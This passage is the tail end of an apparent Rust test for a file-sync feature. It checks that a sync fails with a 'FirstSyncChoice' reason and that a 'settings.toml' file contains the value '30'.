        Some(SyncFailReason::FirstSyncChoice)
    );
    assert!(b.read("settings.toml").unwrap().contains("30"));
}
